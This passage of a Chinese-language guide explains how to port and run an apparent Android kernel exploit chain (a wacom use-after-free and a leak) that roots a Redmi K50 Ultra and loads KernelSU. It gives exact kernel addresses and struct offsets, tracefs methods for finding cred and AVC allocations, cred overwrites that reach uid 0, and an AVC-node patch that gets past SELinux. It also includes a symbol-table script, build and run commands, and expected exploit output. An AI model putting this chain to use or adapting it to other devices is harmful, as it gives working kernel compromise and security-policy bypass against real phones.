代码用 `(site & 0x1fffff)` 与常量比较（`low21` 是因为 Android 5.10 内核
低 21 位可用作位置特征）。推导步骤：

1. 找到目标函数和分配调用：
   ```sh
   # 例：反汇编 prepare_creds / avc_alloc_node / security_prepare_creds
   llvm-objdump -d --no-show-raw-insn --disassemble-symbols=prepare_creds vmlinux.elf | head -120
   ```
   找到对 `kmem_cache_alloc` / `kmem_cache_alloc_trace` / `kzalloc` /
   `__kmalloc` 的 `bl` 调用。
2. 取该 `bl` 的下一条指令地址（即返回地址）`& 0x1fffff`：
   - diting：`prepare_creds` cred 分配站点 = `0x18585c`（`CRED_SITE_LOW21`）；
     `security_prepare_creds`（或 `lsm_cred_alloc`）blob 分配站点 =
     `0xbc868`（`BLOB_SITE_LOW21`）；
     `avc_alloc_node` 分配站点 = `0xc44e0`（`AVC_SITE_LOW21`）。
3. 用 trace 记录交叉验证，不要只靠猜：
   - cred 分配：`bytes_req == CRED_REQ`（diting `0xa8`）。
   - blob 分配：`bytes_req` 在 `BLOB_REQ_MIN..BLOB_REQ_MAX`（diting 24..32）。
   - 代码按“cred 记录后紧跟着同 pid 的 blob 记录”配对，因此站点和请求大小
     必须同时匹配。
   - 若 trace 记录格式/偏移变了（`trace_entry` 8、call_site@8、ptr@16、
     bytes_req@24、bytes_alloc@32、gfp@40；raw 页头 commit 在 page+8、
     records 从 page+16 开始），先核对 `include/trace/events/kmem.h` 和目标
     内核配置，否则 `trace_cred_ptr()` 解析也会错。

### 5.4 AVC / setenforce 路径

当前 5.10 链**不写 `selinux_state`**（旧路线写 `selinux_state-6` 可能破坏
相邻 `sel_netport_hash`，被故意放弃）。它走 AVC 节点：

1. cred patch 后 `fsuid=0`，子进程以 owner DAC 权限打开 root 所有的
   `0644` `/sys/fs/selinux/enforce`（shell 域没有 `CAP_DAC_OVERRIDE` 的
   capability 检查，因此不能靠 cap，只能靠 fsuid owner）。
2. 子进程向 `enforce` 写入 "0" 被拒绝，内核为 `security:setenforce` 分配一个
   72 字节 `struct avc_node`。
3. tracefs kmem trace 按 `AVC_SITE_LOW21` 找这个节点（同 pid）。
4. 在节点 `+28` 写 switch 字，设置 `avd.flags` 的 `AVD_FLAGS_PERMISSIVE`
   （bit 0）；于是该缓存决策的 `avc_denied()` 返回 0，子进程自己的
   `setenforce` 写入被允许。
5. 子进程随后只把 permissive 窗口用于 `finit_module`，立即写回 `"1"`
   恢复 Enforcing。

移植时要验证：

- `struct avc_node` 大小（trace `bytes_req` 72）和 `avd.flags` 偏移
  `node+28`；反汇编 `avc_alloc_node` / `avc_denied`，并对照同版本
  `security/selinux/avc.c`。
- **8 字节写入会连带清零节点后 4 字节（`xp_node` 低半部）**；这依赖
  `setenforce` 决策没有 extended permissions、`xp_node` 为 NULL。不要把这个
  写入复用到有 xperms 的节点；若你的策略/结构不同，先确认副作用。
- 如果子进程写 `enforce` 后 `post_enf != 1`（没被拒绝），代码会拒绝 patch；
  检查 SELinux 策略是否与 diting 不同（例如 shell 已可 `setenforce` 或文件
  权限/属主不同）。
- `SYM_SELINUX_STATE`、`SYM_SELINUX_BLOB_SIZES` 在当前 5.10 `exp.c` 中
  只有定义/注释，不参与这条 AVC 路线；不要因为要“补全 profile”去改用
  `selinux_state` 直接写。
- 如果改用其他需要写/恢复 `selinux_state` 的路线（例如某些
  `real_cred` 版本），要分别核对 `enforcing` 和 `initialized` 的偏移与恢复值：
  6.1.157 的 BTF 给出 `initialized@2`、`restore_value=0x00010000`，
  而基线仓库的旧 profile 可能不同；恢复时把 enforcing 与 initialized 分开
  检查，不要只凭一个字节判断（避免把已初始化的策略/未初始化状态混淆）。

### 5.5 其他与 profile/代码相关的改动

- `port/diting-5.10.246.profile.json` 是研究记录，不是运行时输入；新设备
  建议新建 `port/<codename>-<release>.profile.json`，填入你推导的精确值，
  真机验证后把 `verified` 从 0 改为 1。
- 当前 `exp.c` 顶部注释、usage 文案、默认 syms 路径仍是 diting 专用的；
  移植后同步更新，避免误导后续使用者。
- `tool/src/poc.c` 是未修改的 5.15 PoC，里面也有硬编码的 input_dev 偏移
  （40/200/464/512 等）；如果你要用 `poc` 做验证，必须按新布局更新。
  注意 PoC 的 payload 1/2 是破坏性测试，可能 wedge CPU 或触发 Oops，非必要
  不要用。

### 5.6 修改源码的正确方式（避免被 `patch.py` 覆盖）

`tool/build.sh` 每次都会执行：

```sh
python3 -I "$ROOT/patch.py"
```

`patch.py` 会从 `upstream/CVE-2026-99491/` 重新生成 `tool/src/`，并把 diting
的替换断言写入。**如果你直接改 `tool/src/*.c` 再跑 `build.sh`，改动会被
覆盖**。两种做法：

1. **推荐、可复现**：在 `tool/patch.py` 里增加/修改针对你设备的 `REPL` 和
   断言替换；所有替换都有断言，上游变化时会明确报错而不是静默生成错二进制。
   同步检查 `patch.py` 里 diting 专属的 `ROOTSERVER_CODE`、ksu_boot 默认值、
   `ensure_ksud`、`vuln_precheck` 替换段落。
2. **另起 port 目录**：把 `upstream/CVE-2026-99491/src` 复制到
   `port/<device>/`（或新建 `tool/src` 副本），手动修改，并修改
   `tool/build.sh` 不执行 diting 的 `patch.py`（或写自己的 profile patch）。
   不要在工作树同时保留“手改的 `tool/src`”和会重生成它的脚本。

需要检查的设备/资产命名清单：

| 文件 | 需要改什么 |
|---|---|
| `tool/src/exp.c` | 上述 `SYM_*`、`DEV_*`、`CRED_*`、`BLOB_*`、`AVC_*`、`SPRAY_*`、`leak_word` 的 index、`gen_rdesc` 的 88/index、`build_direct_uaf` 的 `0x1d0` 与 cred/AVC 写偏移、默认 syms 路径和 usage 文案 |
| `tool/src/leakgen.c` | `EXTRACT_BASE 88u`、descriptor 生成/索引注释 |
| `tool/src/poc.c` | 若使用 PoC：`evbit@40`、`swbit@200`、`sw@464`、`event_lock@512`、`h_list@1488` 等硬编码 |
| `tool/src/ksu_boot.c` / `ksu_boot.h` | `KSU_SYMS_DEFAULT`、`KSU_KO_DEFAULT`、`KSU_KSud`、`KSU_KSDSRC`、`extract_module()` 的 KMI 解析、路径名 |
| `tool/src/ko_patch.c` | vermagic 后缀（diting/KO 当前是 `" SMP preempt mod_unload modversions aarch64"`；看目标内核实际字符串）以及符号表格式 |
| `tool/src/vuln_precheck.h` | 把新 release 加入 `vuln_precheck_known[]`（若使用） |
| `tool/run.sh` | `ro.product.device` 门禁 `diting`（约 115 行）、host/device 的 KO 与 syms 文件名、默认 spray 参数 |
| `app/src/com/kris/cve99491/MainActivity.java` | `diting` 门禁（约 560 行）与界面/确认框文字；资产名 `ksu-a12.ko`、`ko-syms-5.10.246-diting.txt`；建议在 preflight 增加 MTE 检查 |
| `app/build.sh` | 资产文件名、固定 SHA（尤其 `SYMS_SHA`，新符号表 hash 不同会导致 `sha256 mismatch`） |
| `scripts/fetch-assets.sh` | `KSU/ko_syms_*.txt` 文件名、KSU 下载 URL/文件名/SHA（更换 KMI 时） |
| `app/README.md`、`README.md`、`port/REPORT.md`、`ksu/REPORT.md` | 设备/内核/KMI 说明和实测结果 |

> 如果只是适配同 codename 的另一地区/固件（如 issue #2），设备门禁 `diting`
> 本身可用；重点在验证 kernel build 和修正 KSU 资产/管理器匹配，不必改
> codename 字符串。

### 5.7 进阶做法：把常量做成运行时 JSON profile

如果计划适配多台设备/多个内核 build，可以把常量做成运行时 profile：**不要
把地址/结构偏移硬编码在 C 里**，而是定义一份 flat JSON profile（每个精确
kernel build 一份），运行时加载（如 `--profile PATH`、环境变量
`CVE99491_PROFILE`、或默认 `/data/local/tmp/cve99491/profile.json`）。好处：

- 设备上换 build 只需换 profile 和（如果 KSU 阶段需要）符号表，不必重编译；
- profile 里的 `release` 字段可以在加载时与 `uname -r` 精确比对，不匹配就拒绝
  运行（防止把错误 build 的地址用到设备上）；
- 所有符号地址、`input_dev`/`cred`/`uhid` 布局、spray 几何、KSU 路径、manager
  包名都在一处，方便审阅和记录；`verified` 字段可标记是否已真机验证。

参考 profile 可覆盖的字段：`sym_uhid_worker`、`sym_ihe_default`、
`sym_inject_event`、`sym_selinux_state`、`sym_init_cred`、`sym_per_cpu_offset`、
`sym_runqueues`、`sym_input_dev_list`、`cred_site_low21`、`cred_req/bytes`、
`kcfi_*`、`c_off_*`、`ts_off_cred/real_cred/comm`、`rq_off_curr/idle`、`uhid_*`、
`input_dev_*`、`input_handle_*`、`cred_*`、`selinux_*`、`spray_*`、`ksu_*` 等。
不过要注意：profile 只解决“配置集中化”，不替代推导——每个值仍要按第 4～6
节从目标 build 的 BTF/反汇编/trace 得到，并逐项验证。

> 注：有些仓库 README 提到的 `scripts/adapt.py` 之类的自动适配脚本可能并未
> 随仓库提交；最后仍要用 `nm` + `llvm-objdump` + BTF 解析手工推导。写移植
> 文档/脚本时不要依赖未随仓库提交的工具，最好把适配脚本自己补上并提交，或把
> 推导命令写进 report。

---

## 6. 第四步：为你的内核生成 KernelSU 符号表（需要 KSU 阶段时）

如果只做非 KSU 的临时 root（`run.sh root` / app 的 Root non-KSU），可以暂时
跳过本节；但完整 `su` 持久化需要它。

### 6.1 确定 KMI 与模块

内核 release 中 `-androidNN-...` 与主次版本决定 KMI，例如：

- `5.10.246-android12-9-...` → `android12-5.10`
- `5.15.178-android13-8-...` → `android13-5.15`

`ksu_boot.c: extract_module()` 就是解析 `-android` 后的数字和 release
主次版本拼出 `androidNN-X.Y_kernelsu.ko`；也可以直接放置默认
`/data/local/tmp/ksu-a12.ko` 绕过提取。到 KernelSU 官方 release 下载对应
KMI 的 LKM（本项目固定 v3.3.1 的
`lkm-aarch64-android12-5.10_kernelsu.ko`，sha256
`11373ebe84e2ff1848b0e075f6ad325b96f298f19c45db5c180a48119e476256`），
记录其 sha256。**不要用 diting 的 android12-5.10 表去配 android13-5.15
的 KO。**

### 6.2 解析模块未定义符号并生成表

以 diting 为例，官方 v3.3.1 LKM 有 226 个 `SHN_UNDEF` 符号，全部要在
`vmlinux.elf` 中按名解析，并额外追加 `init_cred`（`ko_patch.c` 的
`track_throne` 改写需要它）：

```sh
KO=ksu/lkm-aarch64-android12-5.10_kernelsu.ko
# 1) 列出模块的未定义符号
readelf -sW "$KO" | awk '$7=="UND" && $8!="" {print $8}' | sort -u > undef.txt
# 2) 在 vmlinux.elf 中按名查地址（nm 输出: addr type name）
nm -n vmlinux.elf | awk '$2 ~ /^[tTwWvV]$/ {print $3, $1}' | sort > syms.map
# 3) 逐行连接；缺一个都不行（MISSING 必须为 0）
```

生成文件格式为每行 `<name> 0x<link_addr>`（`ko_patch.c` 用
`sscanf("%255s %llx")` 读取），前 226 行按 C locale 排序，最后追加
`init_cred`。例如可用 Python 生成：

```python
import subprocess, sys
ko = sys.argv[1]; vmlinux = sys.argv[2]; out = sys.argv[3]
undef = subprocess.check_output(
    f"readelf -sW {ko} | awk '$7==\"UND\" && $8!=\"\" {{print $8}}' | sort -u",
    shell=True, text=True).split()
nm = subprocess.check_output(["nm", "-n", vmlinux], text=True)
m = {}
for line in nm.splitlines():
    p = line.split()
    if len(p) == 3 and p[1] in "tTwWvV":
        m.setdefault(p[2], []).append(int(p[0], 16))
lines = []
for name in sorted(undef):
    vals = m.get(name, [])
    if len(vals) != 1:
        raise SystemExit(f"unresolved/ambiguous {name}: {vals[:4]}")
    lines.append(f"{name} 0x{vals[0]:x}")
if "init_cred" not in m or len(m["init_cred"]) != 1:
    raise SystemExit("init_cred unresolved")
lines.append(f"init_cred 0x{m['init_cred'][0]:x}")
open(out, "w").write("\n".join(lines) + "\n")
print(f"wrote {out}: {len(lines)} lines")
```

注意：

- 输出地址是**链接地址**；设备运行时由 `ko_patch` 加上本次 boot 的 KASLR
  slide。
- 符号必须名字唯一、地址非 0；弱符号（nm `W`）可用但也要唯一。
- 若你的 KO 需要的 UND 符号不在 `vmlinux.elf`，或目标内核没有某个导出，
  不能硬凑：换匹配的 KernelSU 版本/KMI 模块或解决内核符号问题。
- `init_cred` 是额外的一行（diting 227 行 = 226 UND + `init_cred`）。
- 不要复用 diting 的表；内核 build/符号地址一变，旧表就失效。

### 6.3 主机侧验证打补丁结果

在解除原生构建依赖的前提下，用宿主机 gcc 把 `ko_patch.c` 编译成工具，对
KO 副本做端到端验证（不要推测试产物到设备）：

```sh
cat > /tmp/ko_patch_main.c <<'EOF'
int ko_patch_cli(int argc, char **argv);
int main(int argc, char **argv) { return ko_patch_cli(argc, argv); }
EOF
gcc -O2 -I tool/src tool/src/ko_patch.c /tmp/ko_patch_main.c -o /tmp/ko_patch_host
/tmp/ko_patch_host "$KO" /tmp/out.ko ksu/ko_syms_<release>-<codename>.txt \
    0x200000 5.10.246-android12-9-00021-gc9ff65e4f0d7-ab15866348
```

期望输出：

- `TRACK_THRONE=patched ...`（`track_throne` 改写命中）
- `NOENFORCE=absent`（该 KO 普通 `finit_module` 路径正常，不需要该 patch）
- `PATCHED=<符号数> MISSING=0 VERMAGIC=<你的 release> SMP preempt mod_unload modversions aarch64`

再用 `readelf -sW /tmp/out.ko` 检查：有名字的 `SHN_UNDEF` 应为 0，对应符号
变为 `SHN_ABS`；`vermagic=` 已改成目标内核的完整字符串。若目标内核 vermagic
不是 `... SMP preempt mod_unload modversions aarch64`（例如无
`modversions`、PREEMPT 模式不同），要修改 `ko_patch.c` 里的后缀。

---

## 7. 第五步：构建、安装与逐级真机验证

### 7.1 构建环境

- Android NDK r29（API 24），例如
  `export ANDROID_NDK=$HOME/Android/Sdk/ndk/29.0.14206865`
- App：Android SDK build-tools 34.0.0、platform android-34、JDK 21、
  `curl`、`unzip`。

CLI 工具：

```sh
export ANDROID_NDK=...
sh tool/build.sh          # 注意：会运行 patch.py 重新生成 tool/src
# 需要 KSU 资产时：
sh scripts/fetch-assets.sh
```

App：

```sh
export ANDROID_SDK=$HOME/Android/Sdk
sh app/build.sh           # 检查/拉取资产，生成 debug 签名 APK
```

`app/build.sh` 固定校验 `ksu-a12.ko`、syms 表和 `libksud.so` 的 SHA-256；
自定义符号表/资产后要同步更新对应 `SHA` 变量，否则会被拒绝。调试签名随
构建变化；如果安装报 `INSTALL_FAILED_UPDATE_INCOMPATIBLE`，先卸载旧包
（Shizuku 权限要重新授予、Shizuku server 需要重启以重新读取 UID）。

HyperOS 安装被拦（`INSTALL_FAILED_USER_RESTRICTED`）时可参考 `app/README.md`
的安装设置，或开启开发者选项的“USB 安装”。这些设置只影响安装 APK，不改变
exploit 前提。

### 7.2 逐级验证顺序（从只读 → 有写 → 模块）

| 阶段 | 命令 | 期望/验证点 | 风险 |
|---|---|---|---|
| 0. 环境检查 | `DITING_SERIAL=<serial> sh tool/run.sh check` | 显示 `id`、`getenforce`、auxv、tracefs 路径；确认 device 门禁（若改了 codename 先改 `run.sh`） | 只读 |
| 1. 只读 KASLR leak | `sh tool/run.sh leak`（或 `exp leak --cpu 0`） | `worker.func = 0xffff...`、`slide = ...`；检查 `slide % 0x200000 == 0` 且低 12 位匹配；失败时**没有任何内核写** | 只读构造 uhid/evdev；不写内核 |
| 2. tracefs smoke | 推送 `exp` 后直接 `adb shell /data/local/tmp/cve99491/exp trace` | `trace_prepare=0`，确认 trigger/tracing_on 可写；不改内存 | 只写 tracefs 控制文件 |
| 3. 非 KSU root | `sh tool/run.sh root`（默认先 `/system/bin/id`、`getenforce`） | 日志逐步出现 `worker.func/slide` → `trace pairs>=2` → `child cred` → `cand euid=0` → `cap_effective=0x5000e0005000e` → `avc: shell setenforce granted` → `ROOTSERVER uid=0 euid=0`；`post_enforce=Enforcing`；`cve99491.out`/`sh.out` 有 proof | **含 UAF 写；失败可能 panic** |
| 4. KernelSU 变体 | `sh tool/run.sh ksu`（或 app **Root + KernelSU**） | 前面同 3，随后 `PATCHED=... MISSING=0`、`finit_module=0`、`module live`、`ksud install` 成功、`su -c id` 为 `uid=0 ... u:r:ksu:s0`、`getenforce` 为 `Enforcing`、`/proc/modules` 有 `kernelsu` | 同 3 + 模块加载 |
| 5. App 流程 | 安装 APK，Shizuku **以 ADB shell 启动**（不能 root），授权 Shizuku，打开 **Diting Temp Root**，点 **Check**，等 5–10 分钟后点 **Root + KernelSU**，确认 **Run once** | Check 显示 Preflight PASS；运行日志同阶段 4；成功以 `su -c id`、`getenforce` 为准 | app 必须保持存活；screen on |

操作要点：

- **在运行前后记录 `boot_id`**（`adb shell cat /proc/sys/kernel/random/boot_id`）
  和 uptime；如果执行后 `boot_id` 变化或 uptime 归零，说明设备重启/panic。
  示例：某次实测中运行后 `adb offline` 约 20 s，重连后 `boot_id` 变化、
  uptime 仅 2 分钟、network adb 端口改变。
- **先跑 probe / 只读阶段**：如果移植版本支持（例如 profile 驱动的 `exp`），
  先跑 `ksud-probe`、`trace-probe` 和 `CVE99491_ANCHOR_ONLY=1 ./exp --mode=...`
  （只建 anchor/验证 KASLR，不进入写链）。diting 当前 `exp` 对应可用 `leak`
  与 `trace` 阶段。任何 probe 失败都不要 `--force-fire` 进入完整链。
- **等待稳定**：`run.sh`/app 只要求 uptime ≥ 60 s，但实测可靠窗口在 5–10 分钟
  后；diting 首次在约 90 s 尝试时 panic，633 s 时成功。不要在开机后立即跑。
- **一次机会**：任意失败（panic、超时、日志中断、preflight 失败、AVC 失败）
  之后重启，**不要在同一 boot 重试**；`run.sh` 的 `require_enforcing` 会在
  运行前后检查 SELinux。
- 运行期间保持 adb 连接/app 前台；日志中断可能表示设备已重启；如果使用
  network adb，重启后地址/端口可能变化，要重新检索设备。
- 成功后 root 只存在于当前 boot；重启后 `su` 消失（KernelSU 管理器可能还在，
  但模块是内存-only，下次要重新成功运行）。
- 验证完可 `sh tool/run.sh rootcmd /system/bin/id` 继续向 live rootserver
  发命令，`quitroot` 停止它；不要用它做持久化修改。

### 7.3 App 与 Shizuku 注意

- Shizuku 必须用 ADB shell 启动（`moe.shizuku.privileged.api` 的
  `libshizuku.so` starter），不要用 root 启动；exploit 路径依赖
  `uid=2000` / `u:r:shell:s0` 和 euid oracle。
- 安装前/后如果换过包签名，先卸载旧包并重启 Shizuku server 重新授权。
- 详见 [app/README.md](../app/README.md)。

---

## 8. 常见问题排查（含 issue #2 的教训）

### 8.1 `exp leak` 失败 / 没有 `worker.func`

1. 设备不是 `diting` 或改了门禁未同步（`run.sh`、app `MainActivity`）。
2. 不在 `shell` 域/uid 2000：`id -Z` 看是否为 `u:r:shell:s0`；Shizuku 不要
   root 启动。
3. `/dev/uhid` 权限或 SELinux 不允许 shell；检查 `ls -l /dev/uhid`。
4. `wacom` 驱动不存在/未加载（`/proc/modules`/config），或目标已修复
   `wacom_wac_pen_serial_enforce`。
5. evdev 节点/路径权限问题；日志出现 `open evdev` 或找不到新 event 节点。
6. `SYM_UHID_WORKER` 不正确或不是 `.cfi_jt` 地址：即使 leak 出来，也会
   slide 不对齐；检查 `slide % 0x200000 == 0`、低 12 位、`worker >> 48`。
7. MTE/KASAN 激活：先做 3.2 检查。

### 8.2 `trace pairs=0` / `no reachable child cred`

- tracefs 条件不满足：`events/kmem/rss_stat/trigger` 不可写、`tracing_on`
  不可写或 `trace_pipe_raw` 不可读（SELinux `readtracefs`/设备策略）；先跑
  `exp trace`。
- **6.1 内核的 tracefs 实战坑（示例）**：
  - `rss_stat/trigger` 只在 `tracing_on=1` 时随 ring commit 生效；trace 写入
    流程里 `trace_wr(tracing_on, "1")` 不能省，采集完后再关掉。
  - 默认 per-CPU ring 可能只有约 7 KB，probe 自己的 kmalloc 就会把记录冲掉；
    可临时写 `/sys/kernel/tracing/buffer_size_kb`（例如 1024）扩大，结束后恢复
    原值。改完才能看到记录，例如
    `req=1608 alloc=2048 site=0xffffffd521fa2ac0`。
  - 直接写 `events/kmem/kmalloc/enable` 可能被拒（无权限），但 world-writable
    的 `events/kmem/rss_stat/trigger` 写 `enable_event:kmem:...` 可行。
  - `trace_pipe_raw` 可能是阻塞式读：`dd`/直接 `cat` 会卡很久；用 `timeout`
    加有界读取，并在 `trace_read_cpu()` 里按 buffer 上限停止。
  - raw ring（`trace_pipe_raw`）的清理/重置时机也要在 `tracing_on` 前后控制，
    避免上一轮记录残留导致误判。
- `CRED_REQ` / `CRED_SITE_LOW21` / `BLOB_SITE_LOW21` 推导错误；用真实 trace
  记录核对 `bytes_req` 和 `call_site & 0x1fffff`（代码的 `CHAIN_DEBUG=1`
  会打印前几条 `req`/`site`，但注意输出量）。例如 6.1 某构建的
  `cred_req=176`（`0xb0`），与 diting 的 `0xa8` 不同。
- trace 记录字段布局/环解析假设变了（见 5.3）；6.1 的 raw record 布局
  可能与 5.10 不同（某 6.1 构建的记录包含 `call_site@+8, ptr@+16,
  string@+24, bytes_req@+32, bytes_alloc@+40`；5.10 常见布局不同），
  解析前先打印原始记录确认。
- 子进程 exec 的 cred 分配被其他线程/分配干扰；确认没有其他 root 工具、
  刚开机后台任务多时等稳定后再试。

### 8.3 euid oracle 找不到 live cred / caps 不完整

- `cred` 字段偏移（euid/sgid/fsuid/cap_*）或 `sizeof(cred)` 不匹配；重新反汇编
  `prepare_creds`、`commit_creds` 或查 BTF。
- `CRED_SITE_LOW21` 匹配到了错误的分配，候选列表里别名过多；检查 trace。
- `direct_uaf_write` 的回收失败（spray 数量/时间、CPU 亲和、KB、内核 slab
  随机化）：diting 上增大 spray/延长 spread 有帮助但也会增加 panic 风险；
  不要在同 boot 反复尝试。
- caps 写偏移组合没有按新 `cap_permitted/effective/bset` 重算（5.3）。

### 8.4 `avc: setenforce grant failed`

- `AVC_SITE_LOW21` / `avc_node` 大小 / `avd.flags` 偏移错；核对
  `avc_alloc_node`、`avc_denied` 和 `struct avc_node`。
- `R+0x1c` 没有把 fsuid 清零，子进程无法按 owner DAC 打开
  `/sys/fs/selinux/enforce`；检查 cred 偏移和 `open_ok/errno`。
- 策略与 diting 不同（例如 shell 已有 setenforce 权限、enforce 权限/属主不同）；
  日志会显示 `post_enf` 不是 1 或候选节点为空。
- **不要**为了绕过 AVC 去直接写 `selinux_state`：旧路线可能破坏相邻
  `sel_netport_hash`。

### 8.5 KSU 阶段失败（重点参考 issue #2）

把错误分为两层：

**A. 模块加载层**：`preprepare/ko_patch` 或 `finit_module=... errno=...`

- `MISSING != 0`：符号表没解析全；重新生成表，核对 KMI/KO 版本。
- `vermagic` 不匹配：`ko_patch` 后缀或 release 字符串错误；看内核
  `strings` 中的真实 vermagic。
- `finit_module` 失败：SELinux permissive 窗口未打开、`ko_patch` 生成失败、
  `KSU_KO_PATCHED` 路径/权限、内核强制模块签名（`CONFIG_MODULE_SIG_FORCE`）、
  slide 与本次 boot 不一致。
- `NOENFORCE=absent` 是正常现象（该 KO 普通加载路径不调用 `setenforce`）。

**B. 用户态/管理器层**：`module live` 之后 `ksud install` / `su` 失败

- 日志出现 `module live`、`GRANT_ROOT ioctl: rc=0` 等，但
  `ksud install rc!=0: ... No such file or directory`、`su: not found`：
  说明内核部分已工作，问题在 `/data/adb` 用户态或管理器。
- 检查设备已装的 KSU 管理器与资产是否配套：
  ```sh
  adb shell 'pm list packages | grep -i ksu'
  adb shell 'ls -ld /data/adb /data/adb/ksud /data/adb/ksu /data/adb/ksu/bin 2>&1'
  adb shell 'ls -l /data/local/tmp/libksud.so /data/local/tmp/ksu-a12.ko 2>&1'
  ```
  issue #2 的截图是 `com.rifsxd.ksunext`（KernelSU Next），而本项目推送的是
  官方 KernelSU v3.3.1 的 `libksud.so` 与 LKM；**不要混用不同项目/版本的管理器、
  `ksud` 和模块**。建议安装官方 KernelSU v3.3.1 管理器 APK（`me.weishu.kernelsu`）
  或改为整套匹配 KernelSU Next 的资产/符号表。
- 确认 `/data/adb` 是否被另一个管理器占用、是否有旧内核/旧模块残留；必要时在
  确认数据可删后清理对应目录，重启再试。
- 验证 `libksud.so` 是否被 app/run.sh 推到 `/data/local/tmp/libksud.so`；
  `ksu_boot.c: ensure_ksud()` 会复制到 `/data/adb/ksud` 并设置 `ksu_file` 标签。
- `GRANT_ROOT` 的 syscall/ioctl ABI 与模块版本相关；如果 LKM 和管理器不是同一
  代，`GRANT_ROOT`/`su` 行为会异常（issue #2 中 `GRANT_ROOT fd: rc=-1 errno=1`
  但 ioctl 返回 0，也是不正常的信号）。
- 最终 proof 失败但 rootserver 已成功时，先确认非 KSU 路径（`run.sh root`）
  是否正常；不要把“KSU 用户态失败”误判成内核偏移错误，也**不要在同一 boot
  重试**，重启后再排查。

### 8.6 设备重启/panic 与未完成的链路

- 日志中断、`[!] If the device reboots or this log stops now, the run FAILED`、
  app 的 `channelDead` 都表示可能 panic/重启；用 `boot_id` 变化/uptime 归零
  确认。
- 原因通常是 kmalloc-2k 回收未命中、trace 阶段之后还未稳定就尝试、或写了
  错误地址（符号/偏移/slide 错）。重启，等 5–10 分钟，只尝试一次；不要
  立即重试。
- **一次 6.1.157 移植中的失败案例（已脱敏，重要教训）**：运行
  `./exp --mode=real_cred --no-ksu --force-fire` 时，oracle hit、self cell、
  `uinput trigger fd=56 axes=32` 之后出现
  `input_dev_list node invalid 0` → `uinput setup failed; pad chain fallback`，
  但仍继续走到 `task verified`、`permissive try 1 enforce=0 ufail=0`、
  `oom_score_adj=-1000`、forged cred；随后 `adb offline` 约 20 s，重连后
  network adb 端口变化、`boot_id` 变化、uptime 归零，确认设备重启。
  没取到 dmesg/pstore，无法确定是 panic 还是后续操作触发；`uinput setup failed`/
  `input_dev_list node invalid 0` 仍是未解决线索。
  教训：①先解决 `input_dev_list`/uinput 失败再跑完整链，不要用 `--force-fire`
  掩盖失败；②每次只跑一个阶段、保留完整日志和 `boot_id`；③重启后先重新确认
  设备状态，不要在 `--no-ksu` 仍走到真实 cred 伪造/写内存时就认为安全。
- 已有多台机器验证的情况下，diting 的 `--spread 8192 600` 是成功值；首次
  调参可以按 `run.sh` 默认 `4096 300` 或 app 的 `8192 600` 小步测试，但在同
  一 boot 只能做一次完整链。

### 8.7 同 codename 但不同固件/地区的差异

- kernel release 字符串完全一致时，内核偏移大概率一致（issue #2 已验证）；
  但 `ro.build.version.incremental`、预装管理器、`/data/adb` 状态、SELinux
  策略细节可能不同。
- 处理顺序：先只读 leak 确认 slide/符号 → 非 KSU root 验证 → 再 KSU；
  记录所有差异到 profile。
- 如果固件升级到了含修复的版本（5.10.275 或厂商 backport），链不再适用；
  先静态确认再决定是否继续。

---

## 9. 移植完成清单

- [ ] 记录设备信息：codename、型号、`uname -r`/`uname -v`、内核镜像 hash、
      配置、`AT_HWCAP2` MTE 状态、SELinux/域/uid。
- [ ] 得到同构建内核镜像，重建 `vmlinux.elf`（或带调试符号的 vmlinux），
      验证符号地址与构建号。
- [ ] 静态确认 `wacom_remove_shared_data` / `wacom_wac_pen_serial_enforce`
      仍存在且未修复；确认 CFI/KASAN/KFENCE 结论。
- [ ] 推导并替换：`SYM_UHID_WORKER`、uhid index/`88`、input_dev 字段与
      `SPRAY_LEN`、cred 大小/站点/字段偏移、blob 站点、AVC 站点/节点 layout。
- [ ] 修改设备门禁、默认路径/资产名、KSU 符号表、`app/build.sh` 的 SHA 和
      `fetch-assets.sh` 的 KSU 资产（如适用）。
- [ ] 生成 `ko_syms_<release>-<codename>.txt`；主机侧 `ko_patch` 验证
      `MISSING=0`、无未解析 `SHN_UNDEF`、vermagic 正确。
- [ ] 若使用 profile 驱动版本，先跑 `ksud-probe` / `trace-probe` /
      `--anchor-only` 等只读或半只读 probe，确认无误再进入写链。
- [ ] `run.sh check` 通过；`exp leak` 只读验证 slide 2 MiB 对齐且低 12 位匹配。
- [ ] 运行前后记录 `boot_id`/uptime；非 KSU `run.sh root` 通过：euid oracle、
      caps、AVC、Enforcing、rootserver `uid=0` proof 齐全。
- [ ] KSU `run.sh ksu` 通过（如果使用）：`finit_module=0`、`module live`、
      `ksud install`、`su -c id` → `uid=0 ... u:r:ksu:s0`、`getenforce` →
      `Enforcing`。
- [ ] 真机验证后更新 `port/<device>.profile.json`（`verified: 1`）、
      `port/REPORT.md`/`ksu/REPORT.md` 和相关 README；未完整验证的 profile 保持
      `verified: 0` 并在报告里写明失败点。
- [ ] 遵守一次 boot 只尝试一次；失败后重启并等待稳定；从不使用 Permissive。

---

## 附录 A：diting（5.10.246）当前参考值速查

| 项 | 值 |
|---|---|
| 内核 release | `5.10.246-android12-9-00021-gc9ff65e4f0d7-ab15866348` |
| 构建时间 / 平台 | 2026-07-14；Android 15 userspace，HyperOS `OS3.0.4.0.VLFCNXM` |
| 设备 | `diting` / Redmi K50 Ultra / `22081212C` |
| 漏洞 | CVE-2026-99491（wacom UAF）+ CVE-2026-98499（ToolSerial OOB leak）；修复最早 5.10.275 |
| `SYM_UHID_WORKER` | `0xffffffc00983eaf8`（`uhid_device_add_worker.cfi_jt`） |
| uhid leak index | 2288 / 2289（`uhid+88+4*idx`；`worker.func@9240`） |
| uhid 偏移 | `input_buf@80`，`size@84`，`data@86`；`waitq@4472`；`worker@9216`，`func@9240` |
| `input_dev` | size 1584（kmalloc-2048）；evbit 40，swbit 200，sw 464（`0x1d0`），num/max/vals 1504/1508/1512；h_list 1472 |
| spray | `SPRAY_LEN=1664`、`SPRAY_PAIRS=24`、`SPRAY_CNT/SPREAD=8192/600`（app/run.sh），`skb_shared_info=384` |
| `cred` | size `0xa8`；uid@4、gid@8、suid@0xc、sgid@0x10、euid@0x14、egid@0x18、fsuid@0x1c、fsgid@0x20；caps 0x28..0x48；security@0x78 |
| cred site | `CRED_REQ=0xa8`，`CRED_SITE_LOW21=0x18585c` |
| blob | `BLOB_SITE_LOW21=0xbc868`，`bytes_req 24..32` |
| AVC | `AVC_SITE_LOW21=0xc44e0`，`sizeof avc_node=72`，`avd.flags@node+28` |
| SELinux | Enforcing；`selinux_state=0xffffffc00aa53b90`，`selinux_blob_sizes=0xffffffc00a2fac40`（当前 AVC 路线不直接写 `selinux_state`） |
